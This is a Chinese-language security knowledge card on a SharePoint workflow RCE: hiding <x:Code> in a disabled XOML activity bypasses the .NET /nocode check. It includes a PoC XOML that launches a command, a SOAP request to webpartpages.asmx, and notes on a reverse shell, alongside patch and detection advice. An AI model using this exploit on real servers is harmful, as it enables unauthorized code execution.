---
id: web-dotnet-sharepoint-xoml-nocode-disabled-activity-rce
title: SharePoint 工作流 XOML /nocode 绕过：x:Code 藏进 Enabled=False 的 activity 躲过 HasCodeWithin 检查，经 webpartpages.asmx 编译即 RCE
type: scenario
domain: web
path: web/dotnet
technique: sharepoint-xoml-nocode-disabled-activity-bypass-rce
tags:
- sharepoint
- dotnet
- workflow
- xoml
- nocode
- rce
- code-injection
- authenticated
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:06:44+08:00'
  notes: 已对照原文与 3 张图核对：XOML 将 <x:Code> 放进 Enabled="False" 的 SequentialWorkflowActivity、HasCodeWithin 修复前对 !Enabled 执行 WalkerAction.Skip、修复后改为 !Enabled && AppSettings.AllowXCode、wfc test.xoml /nocode:+ /checktypes:+、webpartpages.asmx ValidateWorkflowMarkupAndCreateSupportObjects 的 SOAP 请求（图 02 截图含 SOAPAction 与 workflowMarkupText）、2018-07 .NET Framework 补丁修复（只更新 SharePoint 无效）均与原文一致；图 03 Collaborator 回连中的人名/域名未入卡；原文无 CVE 与具体版本号（未实测）
url: /docs/web/dotnet/web-dotnet-sharepoint-xoml-nocode-disabled-activity-rce/
draft: false
kb_aliases:
- SharePoint 工作流 RCE
- XOML nocode 绕过
- Enabled=False 绕过 HasCodeWithin
- ValidateWorkflowMarkupAndCreateSupportObjects
- webpartpages.asmx 工作流编译
- .NET Workflow XOML 代码执行
- /nocode /checktypes 绕过
---

## 一句话结论

.NET Framework 的工作流编译器本可用 `/nocode`（禁止 code-beside 代码）与 `/checktypes`（类型白名单）参数阻止不受信任的工作流执行代码；但它的 `HasCodeWithin` 检查在遍历 activity 时遇到 `Enabled="False"` 的 activity 会直接 `WalkerAction.Skip` 跳过其子树，其中的 `<x:Code>` 根本不被检查——把 `<x:Code>` 包进一个 `Enabled="False"` 的 `SequentialWorkflowActivity` 就能通过 `/nocode` 校验，而其中的代码仍会被编译执行。SharePoint 默认允许低权限认证用户为自己创建个人站点工作流，并经 `/_vti_bin/webpartpages.asmx` 的 `ValidateWorkflowMarkupAndCreateSupportObjects` 在服务端编译 XOML，因此任意已认证 SharePoint 用户可借此在服务器上执行命令。

## 原理

- **.NET Workflow 与 XOML**：`System.Workflow` 工作流用 XOML（XAML）描述，XOML 内可用 `<x:Code>` 嵌入 C# 代码（code-beside 模型）。
- **`/nocode` 的实现**：编译器的 `/nocode` 参数意在禁止 XOML 中出现任何代码，由 `XomlCompilerHelpers.HasCodeWithin(Activity rootActivity)` 用 Walker 遍历 activity 实现；遇到带 `XCodeProperty` 的 activity 就标记有代码并中止。
- **缺陷**：修复前的代码如下（原文摘录）：

```csharp
internal static bool HasCodeWithin(Activity rootActivity)
{
    bool hasCodeWithin = false;
    Walker documentWalker = new Walker();
    documentWalker.FoundActivity += delegate(Walker walker, WalkerEventArgs e)
    {
        Activity currentActivity = e.CurrentActivity;
        if (!currentActivity.Enabled)
        {
            e.Action = WalkerAction.Skip;   // 禁用的 activity 整棵子树被跳过
            return;
        }
        CodeTypeMemberCollection codeCollection = currentActivity.GetValue(WorkflowMarkupSerializer.XCodeProperty) as CodeTypeMemberCollection;
        if (codeCollection != null && codeCollection.Count != 0)
        {
            hasCodeWithin = true;
            e.Action = WalkerAction.Abort;
            return;
        }
    };
    documentWalker.Walk(rootActivity as Activity);
    return hasCodeWithin;
}
```

  遍历器把 `Enabled=False` 的 activity 当作跳过——其中嵌套的 `<x:Code>` 永远不会被看到，`HasCodeWithin` 返回 false，`/nocode` 判定工作流「无代码」而放行。原文另指出「代码是在应用程序检查有效类型之前执行的」，即 `/checktypes` 的类型白名单也没能拦住。
- **修复（2018 年 7 月 .NET Framework 补丁）**：判断改为 `if (!currentActivity.Enabled && AppSettings.AllowXCode)` 才跳过，否则照样检查 `XCodeProperty`。原文强调只更新 SharePoint 不能解决这个问题，必须安装 2018 年 7 月的 .NET Framework 更新。
- **SharePoint 利用面**：默认情况下低权限的 SharePoint 用户可以访问自己的个人站点并为自己创建工作流；SharePoint 在服务端编译工作流时使用 `/nocode` 和 `/checktypes`；XOML 经 `/_vti_bin/webpartpages.asmx` 的 `ValidateWorkflowMarkupAndCreateSupportObjects` 方法（SOAPAction `http://microsoft.com/sharepoint/webpartpages/ValidateWorkflowMarkupAndCreateSupportObjects`）提交。
- **为什么能验证**：原文用 Microsoft Windows Workflow Compiler（`wfc`）本地验证绕过——`wfc test.xoml /nocode:+ /checktypes:+`；在 SharePoint 上用 Burp 重放 webpartpages.asmx 的 SOAP 请求，PoC 用 `Process.Start("cmd.exe","/c calc")` 或 `powershell.exe` 反弹；在 SharePoint Online 上测试时 Collaborator 收到了回连（说明代码确在服务端执行）。

## 触发条件

- 目标为 SharePoint（本地部署或 SharePoint Online），运行在未安装 2018 年 7 月 .NET Framework 安全更新的环境（只更新 SharePoint 无效）。
- 攻击者拥有任意已认证的低权限 SharePoint 用户（默认可访问自己的个人站点并创建工作流）。
- 能访问 `/_vti_bin/webpartpages.asmx` 的 `ValidateWorkflowMarkupAndCreateSupportObjects` 方法（带有效会话认证）。
- 服务端允许 XOML 中的 `<x:Code>` 经 `Process.Start` 执行本机命令。

## 利用步骤

1. 构造恶意 XOML：外层 `SequentialWorkflowActivity` 内嵌一个 `Enabled="False"` 的 `SequentialWorkflowActivity`，把 `<x:Code>`（`System.Diagnostics.Process.Start(...)`）放在该禁用 activity 内。原文 PoC 用 `cmd.exe /c calc`；Burp 截图里改用 `powershell.exe` 配合 `nc -nlvp 443` 监听。
2. 本地验证（概念验证）：`wfc test.xoml /nocode:+ /checktypes:+`——在旧版 .NET Framework 下可编译通过且代码可执行。
3. 在 SharePoint 上以已认证会话构造 SOAP 请求，POST 到 `/_vti_bin/webpartpages.asmx`：
   - `SOAPAction: http://microsoft.com/sharepoint/webpartpages/ValidateWorkflowMarkupAndCreateSupportObjects`
   - `Content-Type: text/xml; charset=utf-8`
   - Body 为 SOAP Envelope，方法体 `ValidateWorkflowMarkupAndCreateSupportObjects` 的 `workflowMarkupText` 放上述 XOML（CDATA）。
4. 发送后服务端编译该 XOML，禁用 activity 里的 `<x:Code>` 执行（calc 或反弹 shell）。
5. 回连验证：用 Burp Collaborator / DNS / 自建监听确认命令执行（原文在 SharePoint Online 上测试时 Collaborator 收到 HTTP 回连）。
6. 修复后复测：安装 2018 年 7 月 .NET Framework 更新后相同 XOML 会被 `HasCodeWithin` 查获，`/nocode` 编译失败。

## PoC

原文 XOML：

```xml
<SequentialWorkflowActivity x:Class="MyWorkflow" x:Name="foobar"
                            xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
                            xmlns="http://schemas.microsoft.com/winfx/2006/xaml/workflow">
 <SequentialWorkflowActivity Enabled="False">
   <x:Code>
     Object test = System.Diagnostics.Process.Start("cmd.exe", "/c calc");
     private void SayHello(object sender,object test)
     {
     //ToDo!
     }
   </x:Code>
 </SequentialWorkflowActivity>
</SequentialWorkflowActivity>
```

本地编译器验证：

```text
wfc test.xoml /nocode:+ /checktypes:+
```

SharePoint SOAP 请求（按原文截图 02 重组的骨架）：

```http
POST /_vti_bin/webpartpages.asmx HTTP/1.1
Host: <sharepoint-host>
SOAPAction: http://microsoft.com/sharepoint/webpartpages/ValidateWorkflowMarkupAndCreateSupportObjects
Content-Type: text/xml; charset=utf-8

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <ValidateWorkflowMarkupAndCreateSupportObjects xmlns="http://microsoft.com/sharepoint/webpartpages">
      <workflowMarkupText><![CDATA[ ...上面的 XOML... ]]></workflowMarkupText>
    </ValidateWorkflowMarkupAndCreateSupportObjects>
  </soap:Body>
</soap:Envelope>
```

修复前后对比（原文，反编译 2018-07 补丁后）：

```csharp
// 旧：只要 Enabled=false 就跳过
if (!currentActivity.Enabled) { e.Action = WalkerAction.Skip; return; }
// 新：仅当 Enabled=false 且 AppSettings.AllowXCode 时才跳过，否则照样检查 XCodeProperty
if (!currentActivity.Enabled && AppSettings.AllowXCode) { e.Action = WalkerAction.Skip; return; }
```

说明：原文未给 CVE 编号，也未给具体 .NET 版本号（只说 2018 年 7 月的 .NET Framework 补丁修复）；SOAP 请求按截图做了删减与占位符替换，未在本地执行。

## 变体与关联

- SharePoint 其他 RCE 卡（均为反序列化路线，非本卡的编译器校验绕过）：[[web-dotnet-deser-sharepoint-picker-hiddenspandata-entityinstanceidencoder-xmlserializer-cve-2019-0604]]、[[web-dotnet-deser-sharepoint-webpart-typeconverter-cve-2020-0932]]、[[web-dotnet-deser-sharepoint-toolshell-cve-2025-53770]]。
- 同技术族但不同手法：[[pentest-initial-access-signed-wfc-xoml-embedded-code-execution]]（利用微软签名的 wfc.exe 直接执行 XOML 内嵌代码，属 LOLBin/免杀；本卡是绕过服务端 `/nocode` 校验，入口与目标不同）。
- 边界：需已认证 SharePoint 用户；需未打 2018-07 .NET Framework 补丁；`/nocode` 未被调用（不同编译入口）时本绕过不适用。
- 检测思路：识别 XOML 中 `Enabled="False"` 且含 `<x:Code>` 的组合；监控 `ValidateWorkflowMarkupAndCreateSupportObjects` 的 SOAP 调用。

## 检测与防御

- **打补丁**：安装 2018 年 7 月的 .NET Framework 安全更新（原文：只更新 SharePoint 无效）。
- **监控**：审计对 `/_vti_bin/webpartpages.asmx` 的 `ValidateWorkflowMarkupAndCreateSupportObjects` 调用；检查 `workflowMarkupText` 里 `Enabled="False"` 嵌套 `<x:Code>` / `Process.Start` / 危险类型的特征。
- **收敛面**：限制普通 SharePoint 用户创建/发布工作流的权限；对 w3wp.exe 派生 cmd/powershell 进程告警；结合 EDR 与出站回连监控（Collaborator/DNS）。
- **检测信号**：同一用户短时间内多次提交工作流 XOML；`workflowMarkupText` 含 `x:Code`；进程链 w3wp.exe → cmd.exe/powershell.exe。
